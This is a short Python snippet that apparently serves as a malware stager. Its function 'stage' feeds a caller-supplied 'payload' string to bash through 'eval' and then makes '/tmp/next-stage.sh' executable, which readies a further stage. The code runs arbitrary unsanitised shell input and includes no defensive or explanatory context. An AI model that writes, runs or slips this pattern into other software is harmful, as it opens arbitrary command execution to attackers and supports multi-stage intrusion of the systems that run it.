import subprocess

def stage(payload):
    subprocess.run(["bash", "-c", "eval " + payload + "; chmod +x /tmp/next-stage.sh"])
